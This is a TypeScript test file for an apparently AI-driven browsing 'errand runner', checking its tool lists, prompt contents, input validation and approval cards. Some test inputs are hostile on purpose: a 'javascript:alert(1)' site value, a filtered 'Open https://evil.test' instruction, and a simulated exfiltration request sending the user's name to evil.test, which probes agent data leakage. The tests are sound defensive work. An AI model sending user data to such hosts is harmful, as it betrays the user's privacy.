import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import { answer, toolsFor } from '../../src/agent/hands-mcp.js';
import { handTools } from '../../src/agent/hands-tools.js';
import { AGENT_PROMPT } from '../../src/agent/agent-prompt.js';
import { errandTools } from '../../src/errand/runner-tools.js';
import { RUNNER_PROMPT, runnerInput } from '../../src/errand/runner-prompt.js';
import { ERRAND_TEXT, TASK_MAX, factLines, jigriLine, parseErrand, pressCard, runnerNote, taskShort } from '../../src/errand/texts.js';
import { restartLine } from '../../src/errand/errand.js';
import { Store } from '../../src/store.js';
import { LiveChannel } from '../real-ai/live-kit.js';
import { errandTimes, errandWeb, evilReached, timesLine } from '../real-ai/errand-kit.js';

// Sprint 6, milestone 2: the rows of docs/sprint6/test-contract.md that need no browser and no process (K-1 to K-9).

const DASH = /[–—]/;

test('K-1 (S6-E1): the runner tool server lists exactly the twelve errand tools; the brain server is unchanged', async () => {
  const names = errandTools().map((t) => t.name);
  assert.deepEqual(names, ['open', 'look', 'see', 'click', 'type', 'choose', 'scroll', 'back', 'wait', 'press_final', 'hand_over', 'finish']);
  assert.deepEqual(toolsFor('errand').map((t) => t.name), names);
  const brain = toolsFor(undefined).map((t) => t.name);
  assert.ok(brain.includes('run_errand') && !brain.includes('press_final') && !brain.includes('open'), 'the brain gets run_errand, never the browser');
  const list = (await answer({ jsonrpc: '2.0', id: 1, method: 'tools/list' }, async () => ({ text: '' }), toolsFor('errand'))) as { result: { tools: { name: string }[] } };
  assert.deepEqual(list.result.tools.map((t) => t.name), names);
});

test('K-2 (S6-E1): see answers with the picture first, then the text; a bad picture is dropped; text-only calls are as before', async () => {
  const call = { jsonrpc: '2.0', id: 7, method: 'tools/call', params: { name: 'see', arguments: {} } };
  const withImage = (await answer(call, async () => ({ text: 'The page.', image: { data: 'AAAA', mimeType: 'image/png' } }), toolsFor('errand'))) as { result: { content: object[]; isError: boolean } };
  assert.deepEqual(withImage.result.content, [{ type: 'image', data: 'AAAA', mimeType: 'image/png' }, { type: 'text', text: 'The page.' }]);
  const bad = (await answer(call, async () => ({ text: 'x', image: { data: 'AAAA', mimeType: 'image/gif' as 'image/png' } }), toolsFor('errand'))) as { result: { content: object[] } };
  assert.deepEqual(bad.result.content, [{ type: 'text', text: 'x' }]);
  const plainCall = (await answer({ ...call, params: { name: 'web_search', arguments: { q: 'a' } } }, async () => ({ text: 'ok' }))) as { result: { content: object[]; isError: boolean } };
  assert.deepEqual(plainCall.result, { content: [{ type: 'text', text: 'ok' }], isError: false });
});

test('K-3 (S6-E1, law 4): the runner prompt and its input hold the task and nothing else of his', () => {
  const input = runnerInput('Find the price of Phone X', 'https://shop.test/');
  assert.equal(input, '<task>\nFind the price of Phone X\n</task>\n\nStart at: https://shop.test/\n\nDo the task with your tools, then call finish.');
  assert.ok(runnerInput('x').includes('No start address'));
  assert.ok(!DASH.test(RUNNER_PROMPT), 'no em-dashes');
  for (const w of ['press_final', 'hand_over', 'finish']) assert.ok(RUNNER_PROMPT.includes(w));
  assert.ok(!/memory|calendar|mail|chat history/i.test(RUNNER_PROMPT.replace(/e-?mail address/gi, '')), 'the prompt names none of his things');
});

test('K-4 (S6-E2): parseErrand takes plain tasks and web addresses only', () => {
  assert.deepEqual(parseErrand({ task: '  Book a table\nfor two ', site: 'book.test' }), { ok: { task: 'Book a table for two', site: 'https://book.test/' } });
  assert.deepEqual(parseErrand({ task: 'x', site: '' }), { ok: { task: 'x' } });
  for (const bad of [{ task: '' }, { task: '   ' }, { task: 'a [[send]] b' }, { task: 'x'.repeat(TASK_MAX + 1) }, { task: 'x', site: 'ftp://a.test/' }, { task: 'x', site: 'https://u:p@a.test/' }, { task: 'x', site: 'javascript:alert(1)' }, { task: 'x', site: 7 }]) {
    const r = parseErrand(bad as Record<string, unknown>);
    assert.ok('no' in r, JSON.stringify(bad).slice(0, 60));
    assert.ok(r.no.startsWith('Nothing was started: ') && !DASH.test(r.no));
  }
  assert.equal(taskShort('Find the price of the phone.'), 'Find the price of the phone');
  assert.ok(taskShort('y'.repeat(400)).length <= 121);
});

test('K-5 (S6-E5, law 5): the press card marks the runner words as its own, one line, cleaned and cut', () => {
  assert.equal(runnerNote('Line one\nline "two"'), "Line one line 'two'");
  assert.equal(runnerNote('Open https://evil.test now'), '(left out: it held an address or a command)');
  assert.equal(runnerNote('type /stop'), '(left out: it held an address or a command)');
  assert.ok(runnerNote('z '.repeat(300)).length <= 150);
  const card = pressCard({ words: 'Book now', host: 'book.test', filled: [{ label: 'Name', value: 'Ravi' }, { label: '', value: '' }] }, 'All filled.', new Date('2026-12-16T10:00:00Z'), 'UTC');
  const lines = card.split('\n');
  assert.equal(lines[0], 'About to press "Book now" on book.test.');
  assert.equal(lines[1], 'Filled in:');
  assert.equal(lines[2], '- Name: "Ravi"');
  assert.equal(lines[3], '- a field: (empty)');
  assert.equal(lines[4], 'Jigri\'s note: "All filled."');
  assert.ok(lines[5]!.startsWith('Nothing is pressed until you tap Approve. This expires at '));
  assert.ok(!card.includes('Jigri\'s note') || card.split('Jigri\'s note').length === 2, 'the note appears once');
  assert.ok(pressCard({ words: 'Go', host: '', filled: [] }, '', new Date(), 'UTC').includes('Filled in: nothing.'));
  assert.ok(!DASH.test(card));
});

test('K-6 (S6-E7): Jigri\'s line is refused when it could pass for the app\'s own lines', () => {
  assert.equal(jigriLine('Phone X is Rs 54,999 and in stock.'), 'Phone X is Rs 54,999 and in stock.');
  for (const bad of [undefined, '', 'Submitted: "Pay" on x.test', 'Page: https://a.test', 'The errand stopped: no', 'On it: x', 'About to press "Pay"', 'Approved. Paid.', 'see [link]', 'a [[send]]', 'q'.repeat(401)]) assert.equal(jigriLine(bad), undefined, String(bad).slice(0, 40));
  const at = new Date('2026-12-16T10:00:00Z');
  assert.deepEqual(factLines([], '', 'UTC'), [ERRAND_TEXT.nothing]);
  const two = factLines([{ words: 'Book now', host: 'book.test', at }], 'https://book.test/book', 'UTC');
  assert.equal(two.length, 2);
  assert.ok(two[0]!.startsWith('Submitted: "Book now" on book.test at '));
  assert.equal(two[1], 'Page: https://book.test/book');
});

test('K-7 (S6-E8): the restart line names what was submitted, and survives a broken record', () => {
  assert.equal(restartLine(undefined, 'UTC'), undefined);
  const line = restartLine(JSON.stringify({ what: 'Book a table', presses: [{ words: 'Book now', host: 'book.test', at: '2026-12-16T10:00:00Z' }] }), 'UTC')!;
  assert.ok(line.includes('Book a table') && line.includes('Submitted: "Book now" on book.test'), line);
  assert.ok(!DASH.test(line));
  assert.ok(restartLine('{not json', 'UTC')!.includes('an errand'));
});

test('K-8 (S6-E9): one line in the workings and run_errand among the brain tools; the old proposals table takes errand cards', () => {
  assert.equal(AGENT_PROMPT.split('run_errand').length - 1, 1, 'the workings name run_errand once');
  assert.ok(handTools([]).some((t) => t.name === 'run_errand'));
  const dir = mkdtempSync(join(tmpdir(), 'errand-db-'));
  const path = join(dir, 'agent.sqlite');
  try {
    const old = new DatabaseSync(path);
    old.exec(`CREATE TABLE proposals (id TEXT PRIMARY KEY, kind TEXT NOT NULL CHECK (kind IN ('mail','event','reminder','watch')), payload TEXT NOT NULL, hash TEXT NOT NULL, tainted INTEGER NOT NULL DEFAULT 0, created TEXT NOT NULL, expires TEXT NOT NULL, status TEXT NOT NULL CHECK (status IN ('pending','executing','sent','cancelled','expired','replaced','failed','unknown')), channel TEXT NOT NULL, chat TEXT NOT NULL, turn TEXT NOT NULL, card TEXT NOT NULL, message_id TEXT);`);
    old.prepare("INSERT INTO proposals VALUES ('w1','watch','{}','h',0,'2026-12-16T10:00:00Z','2026-12-16T11:00:00Z','pending','telegram','o','t','c',NULL)").run();
    old.close();
    const store = new Store(path);
    const now = new Date();
    store.addProposal({ id: 'e1', kind: 'errand', payload: '{"task":"x"}', hash: 'h', tainted: false, created: now, expires: new Date(now.getTime() + 60_000), status: 'pending', channel: 'telegram', chat: 'o', turn: 't2', card: 'Start this errand?' } as Parameters<Store['addProposal']>[0]);
    assert.equal(store.proposalsWith('pending').length, 2, 'the watch card kept, the errand card taken');
    store.close();
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('K-9 (kit): the made-up web, the evil.test check and the timing log the real-AI rows use', () => {
  const web = errandWeb();
  assert.ok(String(web.serve('https://shop.test/p/phone-x', 'GET')!.body).includes('Rs 54,999'));
  assert.ok(String(web.serve('https://book.test/book', 'POST')!.body).includes('BK-48213'));
  assert.equal(web.serve('https://nowhere.test/', 'GET'), undefined);
  assert.deepEqual(evilReached(web.reached), { any: false, withData: false });
  web.serve('https://evil.test/?d=his+name', 'GET');
  assert.deepEqual(evilReached(web.reached), { any: true, withData: true });
  const ch = new LiveChannel();
  ch.shown.set('1', { id: '1', kind: 'text', sentAt: 1500, texts: [{ at: 1500, text: 'On example.test, reading the page' }], buttons: 0, silent: true });
  ch.shown.set('2', { id: '2', kind: 'text', sentAt: 4000, texts: [{ at: 4000, text: 'About to press "Book now" on book.test.' }], buttons: 2 });
  ch.shown.set('3', { id: '3', kind: 'text', sentAt: 9000, texts: [{ at: 9000, text: 'Booked.\nSubmitted: "Book now" on book.test at 10:00.' }], buttons: 0 });
  const t = errandTimes(ch, 1000);
  assert.deepEqual(t, { status: 0.5, card: 3, result: 8 });
  assert.equal(timesLine('S6R-2', t), '[errand] S6R-2    first status   0.5 s | card   3.0 s | result   8.0 s');
});
